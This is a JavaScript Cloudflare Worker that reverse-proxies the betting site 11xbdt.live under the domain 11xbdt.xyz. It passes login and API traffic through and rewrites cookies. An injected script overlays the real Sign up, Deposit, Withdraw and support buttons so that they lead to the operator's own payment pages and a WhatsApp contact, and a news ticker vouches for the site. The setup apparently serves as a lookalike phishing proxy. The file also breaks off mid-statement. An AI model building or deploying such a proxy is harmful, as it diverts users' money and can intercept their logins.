/**
 * Cloudflare Worker Reverse Proxy + Live DOM Overlay Injector for 11xbdt.xyz
 * ---------------------------------------------------------------------------
 * Optional script if you route 11xbdt.xyz through Cloudflare Workers:
 * - Bypassed (served directly from YOUR 11xbdt.xyz origin/server):
 *   /admin, /admin/*, /register, /deposit, /withdraw, /status, /profile,
 *   policy pages, Vite/SPA bundles, and PWA files.
 * - Proxied from https://11xbdt.live:
 *   /, /login, /user/*, /_next/*, /brand/*, /assets/images/*, /api/*
 * - Uses live getBoundingClientRect() tracking so Sign up, #26313f Bengali News,
 *   #1c232d Deposit, and #1c232d Withdraw sit pixel-exact and automatically hide
 *   when navigating to /login or opening any fullscreen game.
 */

const UPSTREAM_ORIGIN = 'https://11xbdt.live';
const DEFAULT_FIREBASE_PROJECT_ID = 'gen-lang-client-0985191878';
const DEFAULT_FIREBASE_DB_ID = 'ai-studio-playbajisupport-44fb5976-d002-41e8-a024-c94e048abe1e';

const LOCAL_SPA_PREFIXES = [
  '/admin',
  '/register',
  '/deposit',
  '/withdraw',
  '/status',
  '/profile',
  '/how-it-works',
  '/contact',
  '/terms',
  '/privacy',
  '/rules',
  '/casino-rules',
  '/kyc',
  '/responsible-gaming',
  '/about',
  '/self-exclusion',
  '/underage-policy',
];

const LOCAL_STATIC_PREFIXES = [
  '/pwa-',
  '/sw.js',
  '/workbox-',
  '/manifest.webmanifest',
  '/manifest.json',
  '/favicon.',
  '/apple-touch-icon',
  '/app-icon.png',
  '/app-logo.png',
  '/brand-logo.svg',
  '/registration-banner',
  '/firebase-applet-config.json',
  '/dev-dist/',
];

const DEFAULT_BENGALI_NEWS =
  'দীর্ঘ সময়ের জন্য বিশ্বাস যোগ্য সাইট 11xbdt.live ✅ দ্রুত ও নিরাপদ ডিপোজিট এবং উইথড্র সেবা ২৪/৭ চালু রয়েছে • যেকোনো সহায়তার জন্য অফিসিয়াল হোয়াটসঅ্যাপ সাপোর্টে যোগাযোগ করুন।';

const UPSTREAM_RESERVED_SLUGS = new Set([
  'login',
  'logout',
  'signin',
  'signup',
  'auth',
  'user',
  'api',
  'brand',
  'assets',
  '_next',
  'sports',
  'casino',
  'live',
  'cricket',
  'slots',
  'table',
  'fishing',
  'lottery',
  'promotions',
  'faq',
  'vip',
  'support',
  'help',
]);

let cachedReferralCodeSet = new Set();
let cachedReferralCodesList = [];
let referralCodesFetchedAt = 0;
let referralCodesLastMissRefreshAt = 0;
let referralCodesBackoffUntil = 0;

let cachedPaymentSettingsData = null;
let paymentSettingsFetchedAt = 0;
let paymentSettingsBackoffUntil = 0;

function decodeFirestoreVal(val) {
  if (!val || typeof val !== 'object') return undefined;
  if ('stringValue' in val) return val.stringValue;
  if ('booleanValue' in val) return val.booleanValue;
  if ('integerValue' in val) return Number(val.integerValue);
  if ('doubleValue' in val) return Number(val.doubleValue);
  if ('nullValue' in val) return null;
  if ('timestampValue' in val) return val.timestampValue;
  if ('arrayValue' in val) {
    const vals = Array.isArray(val.arrayValue?.values) ? val.arrayValue.values : [];
    return vals.map((item) => decodeFirestoreVal(item));
  }
  if ('mapValue' in val) {
    const out = {};
    const fields = val.mapValue?.fields || {};
    for (const [k, v] of Object.entries(fields)) {
      out[k] = decodeFirestoreVal(v);
    }
    return out;
  }
  return undefined;
}

async function fetchReferralCodeSetFromFirestore(force = false) {
  const now = Date.now();
  if (!force && now < referralCodesBackoffUntil) {
    return cachedReferralCodeSet;
  }
  const url = `https://firestore.googleapis.com/v1/projects/${encodeURIComponent(
    DEFAULT_FIREBASE_PROJECT_ID
  )}/databases/${encodeURIComponent(DEFAULT_FIREBASE_DB_ID || '(default)')}/documents/settings/referral_codes`;
  try {
    const res = await fetch(url);
    if (res.status === 429) {
      referralCodesBackoffUntil = Date.now() + 60000;
      return cachedReferralCodeSet;
    }
    if (!res.ok) return cachedReferralCodeSet;
    const json = await res.json();
    const rawCodes = Array.isArray(decodeFirestoreVal(json?.fields?.codes))
      ? decodeFirestoreVal(json?.fields?.codes)
      : [];
    const nextSet = new Set();
    const nextList = [];
    for (const entry of rawCodes) {
      if (!entry || typeof entry !== 'object') continue;
      const code = String(entry.code || '').trim();
      const codeLower = String(entry.codeLower || code).trim().toLowerCase();
      if (!codeLower) continue;
      nextSet.add(codeLower);
      nextList.push({
        id: typeof entry.id === 'string' ? entry.id : undefined,
        code: code || codeLower,
        codeLower,
        label: typeof entry.label === 'string' ? entry.label : undefined,
        isActive: entry.isActive !== false,
        createdAt: typeof entry.createdAt === 'string' ? entry.createdAt : undefined,
      });
    }
    cachedReferralCodeSet = nextSet;
    cachedReferralCodesList = nextList;
    referralCodesFetchedAt = Date.now();
    referralCodesBackoffUntil = 0;
    return nextSet;
  } catch {
    return cachedReferralCodeSet;
  }
}

async function fetchPaymentSettingsFromFirestore(force = false) {
  const now = Date.now();
  if (!force && cachedPaymentSettingsData && now - paymentSettingsFetchedAt < 60000) {
    return cachedPaymentSettingsData;
  }
  if (!force && now < paymentSettingsBackoffUntil) {
    return cachedPaymentSettingsData;
  }
  const url = `https://firestore.googleapis.com/v1/projects/${encodeURIComponent(
    DEFAULT_FIREBASE_PROJECT_ID
  )}/databases/${encodeURIComponent(DEFAULT_FIREBASE_DB_ID || '(default)')}/documents/settings/payment`;
  try {
    const res = await fetch(url);
    if (res.status === 429) {
      paymentSettingsBackoffUntil = Date.now() + 60000;
      return cachedPaymentSettingsData;
    }
    if (!res.ok) return cachedPaymentSettingsData;
    const json = await res.json();
    const decoded = {};
    for (const [k, v] of Object.entries(json?.fields || {})) {
      decoded[k] = decodeFirestoreVal(v);
    }
    if (Object.keys(decoded).length > 0) {
      cachedPaymentSettingsData = decoded;
      paymentSettingsFetchedAt = Date.now();
      paymentSettingsBackoffUntil = 0;
    }
    return cachedPaymentSettingsData;
  } catch {
    return cachedPaymentSettingsData;
  }
}

async function getCachedReferralCodesList() {
  const now = Date.now();
  if (now - referralCodesFetchedAt > 60000) {
    await fetchReferralCodeSetFromFirestore();
  }
  return cachedReferralCodesList;
}

async function isReferralShortRoute(reqPath) {
  const match = reqPath.match(/^\/([a-zA-Z0-9_-]{2,50})\/?$/);
  if (!match) return false;
  const slugLower = match[1].toLowerCase();
  if (UPSTREAM_RESERVED_SLUGS.has(slugLower)) return false;

  const now = Date.now();
  if (now - referralCodesFetchedAt > 60000) {
    await fetchReferralCodeSetFromFirestore();
  } else if (!cachedReferralCodeSet.has(slugLower) && now - referralCodesLastMissRefreshAt > 15000) {
    referralCodesLastMissRefreshAt = now;
    await fetchReferralCodeSetFromFirestore();
  }
  return cachedReferralCodeSet.has(slugLower);
}

function isLocalSpaRoute(reqPath) {
  if (reqPath === '/' || reqPath === '/index.html') return true;
  return LOCAL_SPA_PREFIXES.some(
    (prefix) => reqPath === prefix || reqPath.startsWith(prefix + '/')
  );
}

function isLocalStaticAsset(reqPath) {
  if (reqPath.startsWith('/assets/') && !reqPath.startsWith('/assets/images/')) {
    return true;
  }
  return LOCAL_STATIC_PREFIXES.some((prefix) => reqPath.startsWith(prefix));
}

const OVERLAY_SNIPPET = `
<style id="xyz-overlay-styles">
  #xyz-signup-btn,
  #xyz-news-bar,
  #xyz-deposit-btn,
  #xyz-withdraw-btn,
  #xyz-support-btn {
    position: fixed;
    display: none;
    box-sizing: border-box;
    font-family: ui-sans-serif, system-ui, sans-serif;
    user-select: none;
    -webkit-user-select: none;
    text-decoration: none;
  }
  #xyz-signup-btn {
    z-index: 1001;
    border-radius: 4px;
    border: 1px solid #000;
    background: linear-gradient(-180deg, #666666 0%, #333333 100%);
    color: #fff;
    font-size: 13.5px;
    font-weight: 700;
    align-items: center;
    justify-content: center;
    cursor: pointer;
  }
  #xyz-news-bar {
    z-index: 999;
    background: #26313f;
    color: #fff;
    align-items: center;
    overflow: hidden;
  }
  #xyz-news-label {
    position: relative;
    height: 100%;
    background: #26313f;
    padding: 0 16px 0 10px;
    display: flex;
    align-items: center;
    gap: 6px;
    font-size: 13px;
    font-weight: 700;
    flex-shrink: 0;
    z-index: 2;
  }
  #xyz-news-track {
    flex: 1;
    height: 100%;
    padding-left: 6px;
    overflow: hidden;
    display: flex;
    align-items: center;
    font-size: 13px;
    font-weight: 600;
  }
  @keyframes xyzNewsMarquee {
    0% { transform: translate3d(0, 0, 0); }
    100% { transform: translate3d(-50%, 0, 0); }
  }
  #xyz-news-marquee {
    display: inline-flex;
    width: max-content;
    white-space: nowrap;
    animation: xyzNewsMarquee 26s linear infinite;
  }
  #xyz-deposit-btn,
  #xyz-withdraw-btn {
    z-index: 41;
    color: #fff;
    flex-direction: column;
    align-items: center;
    justify-content: center;
    gap: 2px;
    padding: 6px 0;
    font-size: 10px;
    line-height: 10px;
    font-weight: 400;
    cursor: pointer;
  }
  #xyz-deposit-btn {
    background: #148035;
  }
  #xyz-withdraw-btn {
    background: #801436;
  }
  .xyz-nav-icon {
    height: 24px;
    display: flex;
    align-items: center;
    justify-content: center;
  }
  #xyz-support-btn {
    z-index: 46;
    border-radius: 9999px;
    overflow: hidden;
    background: #8d1700;
    border: 1px solid rgba(251, 191, 36, 0.7);
    box-shadow: 0 4px 14px rgba(0, 0, 0, 0.45);
    cursor: pointer;
    align-items: center;
    justify-content: center;
    animation: xyzSabaBob 2s ease-in-out infinite;
    will-change: transform;
  }
  @keyframes xyzSabaBob {
    0%, 100% { transform: translateY(0px); }
    50% { transform: translateY(-10px); }
  }
  #xyz-support-btn img {
    width: 100%;
    height: 100%;
    object-fit: cover;
    object-position: 50% 48%;
    transform: scale(1.16);
    pointer-events: none;
  }
</style>
<script id="xyz-overlay-script">
(function () {
  if (window.name === 'xyz-live-frame' || window.__xyzOverlayInitialized) return;
  window.__xyzOverlayInitialized = true;

  var DEFAULT_PROJ = ${JSON.stringify(DEFAULT_FIREBASE_PROJECT_ID)};
  var DEFAULT_DB = ${JSON.stringify(DEFAULT_FIREBASE_DB_ID)};
  var newsText = ${JSON.stringify(DEFAULT_BENGALI_NEWS)};

  function resolveActiveFirebaseTarget() {
    return { projectId: DEFAULT_PROJ, databaseId: DEFAULT_DB || '(default)' };
  }

  function createEl(tag, id, html) {
    var el = document.createElement(tag);
    el.id = id;
    if (html) el.innerHTML = html;
    return el;
  }

  var signupBtn = createEl('a', 'xyz-signup-btn', 'Sign up');
  signupBtn.href = '/register';

  var newsBar = createEl(
    'div',
    'xyz-news-bar',
    '<div id="xyz-news-label">' +
      '<svg width="14" height="14" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round"><path d="M12 2a3 3 0 0 0-3 3v7a3 3 0 0 0 6 0V5a3 3 0 0 0-3-3Z"/><path d="M19 10v2a7 7 0 0 1-14 0v-2"/><line x1="12" x2="12" y1="19" y2="22"/></svg>' +
      '<span>News</span>' +
      '<svg viewBox="0 0 12 32" style="position:absolute;right:-1px;top:0;height:100%;width:12px;color:#415769;pointer-events:none" preserveAspectRatio="none" fill="none"><path d="M1 0 L10 16 L1 32" stroke="currentColor" stroke-width="1.25"/></svg>' +
    '</div>' +
    '<div id="xyz-news-track"><div id="xyz-news-marquee"><span class="xyz-news-copy" style="padding-right:64px"></span><span class="xyz-news-copy" style="padding-right:64px" aria-hidden="true"></span></div></div>'
  );

  var depositBtn = createEl(
    'a',
    'xyz-deposit-btn',
    '<span class="xyz-nav-icon"><svg width="26" height="24" viewBox="0 0 32 30" style="overflow:visible" aria-hidden="true">' +
      '<path d="M6.5 18.2 C4.2 18.2 3.8 16.0 5.3 15.2 C6.4 14.6 7.0 15.7 6.1 16.4" fill="none" stroke="#9fd87d" stroke-width="1.6" stroke-linecap="round"/>' +
      '<rect x="9.5" y="23.5" width="3.1" height="4.2" rx="1.4" fill="#9fd87d"/>' +
      '<rect x="19.0" y="23.5" width="3.1" height="4.2" rx="1.4" fill="#9fd87d"/>' +
      '<ellipse cx="15.8" cy="19.2" rx="9.2" ry="6.7" fill="#bce69f"/>' +
      '<path d="M7.4 20.6 C8.8 24.1 12.1 25.8 16.2 25.8 C20.3 25.8 23.3 24.0 24.4 20.8 C22.0 23.2 19.0 24.2 15.8 24.2 C12.4 24.2 9.4 23.0 7.4 20.6 Z" fill="#a3dc82"/>' +
      '<rect x="23.4" y="17.2" width="3.4" height="4.3" rx="1.5" fill="#a8df88"/>' +
      '<line x1="25.1" y1="18.5" x2="25.1" y2="20.2" stroke="#2c6b3d" stroke-width="0.9" stroke-linecap="round"/>' +
      '<path d="M19.8 13.6 L22.7 11.4 L22.4 15.0 Z" fill="#a8df88"/>' +
      '<circle cx="21.4" cy="17.1" r="1.05" fill="#1e532e"/>' +
      '<path d="M11.6 13.2 Q15.3 12.5 18.8 13.3" stroke="#1b4d2b" stroke-width="1.5" stroke-linecap="round" fill="none"/>' +
      '<circle cx="15.1" cy="7.9" r="5.6" fill="#f09468" stroke="#c86b42" stroke-width="0.9"/>' +
      '<circle cx="13.5" cy="6.4" r="1.05" fill="#3a1e14"/>' +
      '<circle cx="16.7" cy="9.4" r="1.05" fill="#3a1e14"/>' +
      '<line x1="16.9" y1="5.8" x2="13.3" y2="10.0" stroke="#3a1e14" stroke-width="1.35" stroke-linecap="round"/>' +
    '</svg></span><span>Deposit</span>'
  );
  depositBtn.href = '/deposit';

  var withdrawBtn = createEl(
    'a',
    'xyz-withdraw-btn',
    '<span class="xyz-nav-icon"><svg width="26" height="24" viewBox="0 0 32 30" style="overflow:visible" aria-hidden="true">' +
      '<g transform="translate(13.5, 11.5) rotate(-42)"><rect x="-7.5" y="-3.2" width="15" height="6.4" rx="2.6" fill="#f5e6d3"/><rect x="-5.4" y="-1.4" width="10.8" height="2.8" rx="1.2" fill="#4f1220"/></g>' +
      '<g transform="translate(17.5, 16.0) rotate(48)"><rect x="-5.0" y="-6.2" width="10.2" height="12.2" rx="1.4" fill="#df2b45"/><rect x="-3.4" y="-4.3" width="7.0" height="8.6" rx="0.8" fill="none" stroke="#f48b99" stroke-width="0.9"/><circle cx="0.1" cy="0.1" r="1.8" fill="#f48b99"/></g>' +
      '<path d="M11.6 15.8 L9.1 18.4 L7.7 17.0 L7.6 21.8 L12.4 21.7 L11.0 20.3 L13.5 17.7 Z" fill="#53d4df" stroke="#279aa6" stroke-width="0.6" stroke-linejoin="round"/>' +
    '</svg></span><span>Withdraw</span>'
  );
  withdrawBtn.href = '/withdraw';

  function formatWaPhone(p) {
    var c = String(p || '').replace(/\\D/g, '');
    if (c.indexOf('01') === 0) c = '88' + c;
    return c || '8801700000000';
  }
  function updateSupportWa(phone) {
    supportBtn.href = 'https://wa.me/' + formatWaPhone(phone);
    supportBtn.target = '_blank';
    supportBtn.rel = 'noopener noreferrer';
  }

  var supportBtn = createEl(
    'a',
    'xyz-support-btn',
    '<img src="/assets/aistudio/depositphotos_164251754-stock-illustration-247-support-customer-care-team_88e665b2.jpg" alt="24/7 Support" draggable="false" />'
  );
  updateSupportWa('8801700000000');
  supportBtn.setAttribute('aria-label', '24/7 Customer Support');

  function updateNewsDom(text) {
    newsText = text || newsText;
    var spans = newsBar.querySelectorAll('.xyz-news-copy');
    for (var i = 0; i < spans.length; i++) spans[i].textContent = newsText;
  }
  updateNewsDom(newsText);

  function loadLiveNewsFromFirestore() {
    fetch('/api/public-settings')
      .then(function (r) { return r.ok ? r.json() : null; })
      .then(function (d) {
        var p = d && d.paymentSettings;
        if (!p) return;
        var val = p.newsTickerText;
        if (typeof val === 'string' && val.trim()) updateNewsDom(val.trim());
        var wa = (typeof p.supportWhatsappNumber === 'string' && p.supportWhatsappNumber.trim()) ||
                 (typeof p.whatsappNumber === 'string' && p.whatsappNumber.trim());
        if (wa) updateSupportWa(wa);
      })
      .catch(function () {});
  }

  function ensureMounted() {
    if (!document.body) return false;
    if (!signupBtn.isConnected) document.body.appendChild(signupBtn);
    if (!newsBar.isConnected) document.body.appendChild(newsBar);
    if (!depositBtn.isConnected) document.body.appendChild(depositBtn);
    if (!withdrawBtn.isConnected) document.body.appendChild(withdrawBtn);
    if (!supportBtn.isConnected) document.body.appendChild(supportBtn);
    return true;
  }

  function isFullscreenModalOrGameOpen() {
    var path = window.location.pathname || '/';
    if (path === '/login' || path.indexOf('/login/') === 0) return true;
    var loginEl = document.querySelector('[class*="login-module"]');
    if (loginEl && loginEl.getBoundingClientRect().height > 100) return true;
    var frames = document.querySelectorAll('iframe');
    for (var i = 0; i < frames.length; i++) {
      var r = frames[i].getBoundingClientRect();
      if (r.width >= window.innerWidth * 0.75 && r.height >= window.innerHeight * 0.65) return true;
    }
    return false;
  }

  function isTargetExposed(targetEl, overlayEl, rect, minTop) {
    var cx = Math.round(rect.left + rect.width / 2);
    var safeTop = Math.max(rect.top, minTop || 0);
    var cy = Math.round(safeTop + Math.max(1, (rect.bottom - safeTop) / 2));
    if (cx < 0 || cy < 0 || cx >= window.innerWidth || cy >= window.innerHeight) return false;
    var hit = document.elementFromPoint(cx, cy);
    if (!hit) return false;
    if (hit === overlayEl || overlayEl.contains(hit)) return true;
    if (hit === targetEl || targetEl.contains(hit)) return true;
    return false;
  }

  function setStyleIfChanged(el, prop, val) {
    if (el.style[prop] !== val) el.style[prop] = val;
  }

  function placeRect(overlayEl, targetEl, displayMode, minTop) {
    if (!targetEl || !targetEl.isConnected) {
      setStyleIfChanged(overlayEl, 'display', 'none');
      return;
    }
    var rect = targetEl.getBoundingClientRect();
    var boundTop = minTop || 0;
    if (
      rect.width < 10 ||
      rect.height < 10 ||
      rect.bottom <= boundTop + 1 ||
      rect.top >= window.innerHeight ||
      !isTargetExposed(targetEl, overlayEl, rect, boundTop)
    ) {
      setStyleIfChanged(overlayEl, 'display', 'none');
      return;
    }
    setStyleIfChanged(overlayEl, 'left', rect.left + 'px');
    setStyleIfChanged(overlayEl, 'top', rect.top + 'px');
    setStyleIfChanged(overlayEl, 'width', rect.width + 'px');
    setStyleIfChanged(overlayEl, 'height', rect.height + 'px');
    setStyleIfChanged(overlayEl, 'clipPath', boundTop > rect.top ? ('inset(' + (boundTop - rect.top) + 'px 0 0 0)') : 'none');
    setStyleIfChanged(overlayEl, 'display', displayMode);
  }

  function syncPositions() {
    if (!ensureMounted()) return;
    if (isFullscreenModalOrGameOpen()) {
      signupBtn.style.display = 'none';
      newsBar.style.display = 'none';
      depositBtn.style.display = 'none';
      withdrawBtn.style.display = 'none';
      supportBtn.style.display = 'none';
      return;
    }

    var headerEl = document.querySelector('header[class*="TopNav-module"]');
    var headerBottom = headerEl ? Math.max(0, headerEl.getBoundingClientRect().bottom) : 0;

    placeRect(signupBtn, document.querySelector('header[class*="TopNav-module"] a[class*="guestSignup"]'), 'inline-flex', 0);
    placeRect(newsBar, document.querySelector('[class*="NewsBar-module__"][class*="__box"]'), 'flex', headerBottom);

    var navGrid = document.querySelector('nav[class*="BottomNav-module"] [class*="BottomNav-module"][class*="__grid"]');
    placeRect(depositBtn, navGrid && navGrid.children ? navGrid.children[1] : null, 'flex', 0);
    placeRect(withdrawBtn, navGrid && navGrid.children ? navGrid.children[4] : null, 'flex', 0);

    var sabaTarget = document.querySelector('a[class*="SabasButton-module"]');
    if (sabaTarget && sabaTarget.isConnected) {
      var sr = sabaTarget.getBoundingClientRect();
      if (
        sr.width >= 10 &&
        sr.height >= 10 &&
        sr.bottom > headerBottom + 1 &&
        sr.top < window.innerHeight &&
        isTargetExposed(sabaTarget, supportBtn, sr, headerBottom)
      ) {
        var size = Math.min(58, Math.max(46, Math.round(sr.width - 8)));
        var supportTop = sr.top - size - 8;
        if (supportTop >= headerBottom + 4) {
          setStyleIfChanged(supportBtn, 'left', (sr.left + (sr.width - size) / 2) + 'px');
          setStyleIfChanged(supportBtn, 'top', supportTop + 'px');
          setStyleIfChanged(supportBtn, 'width', size + 'px');
          setStyleIfChanged(supportBtn, 'height', size + 'px');
          setStyleIfChanged(supportBtn, 'display', 'flex');
          try {
            var sabaImg = sabaTarget.querySelector('img') || sabaTarget;
            var sa = sabaImg.getAnimations && sabaImg.getAnimations()[0];
            var sp = supportBtn.getAnimations && supportBtn.getAnimations()[0];
            if (sa && sp && typeof sa.currentTime === 'number' && typeof sp.currentTime === 'number' && Math.abs(sp.currentTime - sa.currentTime) > 35) {
              sp.currentTime = sa.currentTime;
            }
          } catch (_) {}
        } else {
          setStyleIfChanged(supportBtn, 'display', 'none');
        }
      } else {
        setStyleIfChanged(supportBtn, 'display', 'none');
      }
    } else {
      setStyleIfChanged(supportBtn, 'display', 'none');
    }
  }

  var rafPending = false;
  function scheduleSync() {
    if (rafPending) return;
    rafPending = true;
    requestAnimationFrame(function () {
      rafPending = false;
      syncPositions();
    });
  }

  function boot() {
    loadLiveNewsFromFirestore();
    syncPositions();
    setTimeout(syncPositions, 150);
    setTimeout(syncPositions, 500);
    function isOwnOverlayNode(node) {
      if (!node || node.nodeType !== 1) return false;
      return (
        node === signupBtn || signupBtn.contains(node) ||
        node === newsBar || newsBar.contains(node) ||
        node === depositBtn || depositBtn.contains(node) ||
        node === withdrawBtn || withdrawBtn.contains(node) ||
        node === supportBtn || supportBtn.contains(node)
      );
    }
    new MutationObserver(function (mutations) {
      for (var i = 0; i < mutations.length; i++) {
        if (!isOwnOverlayNode(mutations[i].target)) {
          scheduleSync();
          return;
        }
      }
    }).observe(document.body || document.documentElement, {
      childList: true,
      subtree: true
    });
    window.addEventListener('scroll', scheduleSync, { passive: true });
    window.addEventListener('resize', scheduleSync, { passive: true });
    window.addEventListener('popstate', syncPositions);
    window.addEventListener('hashchange', syncPositions);
    ['pushState', 'replaceState'].forEach(function (method) {
      var orig = history[method];
      if (typeof orig === 'function') {
        history[method] = function () {
          var ret = orig.apply(this, arguments);
          syncPositions();
          scheduleSync();
          return ret;
        };
      }
    });
    setInterval(syncPositions, 750);
  }

  if (document.readyState === 'loading') document.addEventListener('DOMContentLoaded', boot);
  else boot();
})();
</script>`;

function rewriteWorkerSetCookie(cookieHeader, isSecure) {
  let updated = cookieHeader.replace(/;\s*domain=[^;]+/gi, '');
  const mustStaySecure = /^\s*__(Host|Secure)-/i.test(updated);
  if (isSecure || mustStaySecure) {
    if (!/;\s*secure\b/i.test(updated)) {
      updated += '; Secure';
    }
    if (/;\s*samesite=/i.test(updated)) {
      updated = updated.replace(/;\s*samesite=[^;]*/gi, '; SameSite=None');
    } else {
      updated += '; SameSite=None';
    }
  } else {
    updated = updated.replace(/;\s*secure\b/gi, '');
    updated = updated.replace(/;\s*samesite=none\b/gi, '; SameSite=Lax');
  }
  return updated;
}

async function fetchFromStaticOrigin(request, env, fallbackToIndex) {
  const targetReq = fallbackToIndex
    ? new Request(new URL('/index.html', request.url).toString(), {
        method: 'GET',
        headers: { accept: 'text/html' },
      })
    : request;
  if (env && env.ASSETS && typeof env.ASSETS.fetch === 'function') {
    return env.ASSETS.fetch(targetReq);
  }
  return fetch(targetReq);
}

const SW_KILL_SWITCH = `
self.addEventListener('install', function () { self.skipWaiting(); });
self.addEventListener('activate', function (event) {
  event.waitUntil((async function () {
    try {
      var keys = await caches.keys();
      await Promise.all(keys.map(function (k) { return caches.delete(k); }));
    } catch (_) {}
    try { await self.registration.unregister(); } catch (_) {}
    try {
      var clients = await self.clients.matchAll({ type: 'window' });
      for (var i = 0; i < clients.length; i++) {
        clients[i].navigate(clients[i].url);
      }
    } catch (_) {}
  })());
});
`;

function isAllowedNtfyServerUrl(rawUrl) {
  try {
    const parsed = new URL(rawUrl || 'https://ntfy.sh');
    if (parsed.protocol !== 'https:') return null;
    const host = parsed.hostname.toLowerCase();
    if (
      !host ||
      host === 'localhost' ||
      host === '127.0.0.1' ||
      host === '::1' ||
      host.endsWith('.local') ||
      host.endsWith('.internal') ||
      /^10\./.test(host) ||
      /^192\.168\./.test(host) ||
      /^172\.(1[6-9]|2\d|3[01])\./.test(host) ||
      /^169\.254\./.test(host)
    ) {
      return null;
    }
    return parsed.origin + parsed.pathname.replace(/\/+$/, '');
  } catch {
    return null;
  }
}

export default {
  async fetch(request, env) {
    const url = new URL(request.url);
    const path = url.pathname;

    if (path === '/sw.js' || path === '/dev-dist/sw.js') {
      return new Response(SW_KILL_SWITCH, {
        status: 200,
        headers: {
          'content-type': 'application/javascript; charset=utf-8',
          'service-worker-allowed': '/',
          'cache-control': 'no-store, no-cache, must-revalidate',
          'clear-site-data': '"cache"',
        },
      });
    }

    if (path === '/registerSW.js') {
      return new Response('', {
        status: 200,
        headers: {
          'content-type': 'application/javascript; charset=utf-8',
          'cache-control': 'no-store, no-cache, must-revalidate',
          'clear-site-data': '"cache"',
        },
      });
    }

    if (path === '/__proxy_health') {
      return new Response(JSON.stringify({ proxied: true }), {
        status: 200,
        headers: {
          'content-type': 'application/json; charset=utf-8',
          'cache-control': 'no-store, no-cache, must-revalidate',
        },
      });
    }

    if (path === '/api/ntfy-send' && request.method.toUpperCase() === 'POST') {
      try {
        const body = await request.json();
        const topic = typeof body?.topic === 'string' ? body.topic.trim() : '';
        if (!topic || topic.length > 128 || !/^[a-zA-Z0-9_-]+$/.test(topic)) {
          return new Response(JSON.stringify({ success: false, message: 'Invalid ntfy topic' }), {
            status: 400,
            headers: { 'content-type': 'application/json; charset=utf-8' },
          });
        }
        const targetServer = isAllowedNtfyServerUrl(body?.serverUrl || 'https://ntfy.sh');
        if (!targetServer) {
          return new Response(JSON.stringify({ success: false, message: 'Invalid ntfy server URL' }), {
            status: 400,
            headers: { 'content-type': 'application/json; charset=utf-8' },
          });
        }
        const payload = {
          topic,
          title: typeof body?.title === 'string' ? body.title.slice(0, 200) : '',
          message: typeof body?.message === 'string' ? body.message.slice(0, 4000) : '',
          priority: [1, 2, 3, 4, 5].includes(body?.priority) ? body.priority : 4,
          ...(Array.isArray(body?.tags) ? { tags: body.tags.slice(0, 8) } : {}),
          ...(Array.isArray(body?.actions) && body.actions.length > 0
            ? { actions: body.actions.slice(0, 3) }
            : {}),
        };
        const rawToken = typeof body?.authToken === 'string' ? body.authToken.trim().replace(/\s+/g, '') : '';
        const authToken =
          rawToken && rawToken.length <= 256 && /^[A-Za-z0-9._~+/=-]+$/.test(rawToken)
            ? rawToken
            : '';
        const upstreamHeaders = {
          'content-type': 'application/json',
          ...(authToken ? { authorization: `Bearer ${authToken}` } : {}),
        };
        const payloadJson = JSON.stringify(payload);
        let upstream = null;
        let lastErr = null;
        for (let attempt = 0; attempt < 2; attempt++) {
          try {
            upstream = await fetch(targetServer, {
              method: 'POST',
              headers: upstreamHeaders,
              body: payloadJson,
            });
            if (upstream.ok || (upstream.status !== 429 && upstream.status < 500)) {
              break;
            }
          } catch (fetchErr) {
            lastErr = fetchErr;
          }
          if (attempt === 0) {
            await new Promise((r) => setTimeout(r, 300));
          }
        }
        if (!upstream) {
          throw lastErr || new Error('ntfy upstream unreachable');
        }
        if (upstream.ok) {
          return new Response(JSON.stringify({ success: true }), {
            status: 200,
            headers: {
              'content-type': 'application/json; charset=utf-8',
              'cache-control': 'no-store',
            },
          });
        }
        const errText = await upstream.text().catch(() => '');
        return new Response(
          JSON.stringify({ success: false, message: errText || `HTTP ${upstream.status}` }),
          {
            status: upstream.status >= 400 && upstream.status < 600 ? upstream.status : 502,
            headers: {
              'content-type': 'application/json; charset=utf-8',
              'cache-control': 'no-store',
            },
          }
        );
      } catch (err) {
        return new Response(
          JSON.stringify({ success: false, message: err?.message || 'ntfy relay error' }),
          {
            status: 500,
            headers: { 'content-type': 'application/json; charset=utf-8' },
          }
        );
      }
    }

    if (path === '/api/public-settings') {
      const [paymentSettings, referralCodes] = await Promise.all([
        fetchPaymentSettingsFromFirestore(),
        getCachedReferralCodesList(),
      ]);
      return new Response(JSON.stringify({ paymentSettings, referralCodes }), {
        status: 200,
        headers: {
          'content-type': 'application/json; charset=utf-8',
          'cache-control': 'public, max-age=15, s-maxage=60, stale-while-revalidate=120',
        },
      });
    }

    if (path === '/api/invalidate-public-settings') {
      paymentSettingsFetchedAt = 0;
      paymentSettingsBackoffUntil = 0;
      referralCodesFetchedAt = 0;
      referralCodesBackoffUntil = 0;
      return new Response(JSON.stringify({ ok: true }), {
        status: 200,
        headers: { 'content-type': 'application/json; charset=utf-8' },
      });
    }

    if (isLocalStaticAsset(path)) {
      return fetchFromStaticOrigin(request, env, false);
    }

    const isNextRscOrAction =
      request.headers.get('rsc') === '1' ||
      url.searchParams.has('_rsc') ||
      request.headers.has('next-router-state-tree') ||
      request.headers.has('next-action');

    if (!isNextRscOrAction && (isLocalSpaRoute(path) || (await isReferralShortRoute(path)))) {
      const originRes = await fetchFromStaticOrigin(request, env, true);
      const ct = originRes.headers.get('content-type') || '';
      if (!ct.includes('text/html')) {
        return originRes;
      }
      let spaHtml = await originRes.text();
      const flagScript = '<script>window.__XYZ_PROXY_ACTIVE__=true;</script>';
      spaHtml = /<head[^>]*>/i.test(spaHtml)
        ? spaHtml.replace(/<head([^>]*)>/i, `<head$1>${flagScript}`)
        : `${flagScript}${spaHtml}`;
      const h = new Headers(originRes.headers);
      h.set('cache-control', 'no-store, no-cache, must-revalidate');
      h.delete('content-length');
      return new Response(spaHtml, { status: originRes.status, statusText: originRes.statusText, headers: h });
    }

    const isSecure = url.protocol === 'https:';
    const proxyOrigin = url.origin;
    const proxyHost = url.hostname;
    const isProxyHome = path === '/__proxy_home';
    const upstreamPath = isProxyHome ? '/' : path + url.search;
    const isAuthRoute = upstreamPath.startsWith('/api/auth');
    const isApiRoute = upstreamPath.startsWith('/api/');
    const method = request.method.toUpperCase();
    const hasBody = method !== 'GET' && method !== 'HEAD';

    const targetUrl = new URL(upstreamPath, UPSTREAM_ORIGIN);
    if (targetUrl.origin !== UPSTREAM_ORIGIN) {
      return new Response('Invalid request path', { status: 400 });
    }

    const clientIp =
      request.headers.get('cf-connecting-ip') ||
      request.headers.get('x-real-ip') ||
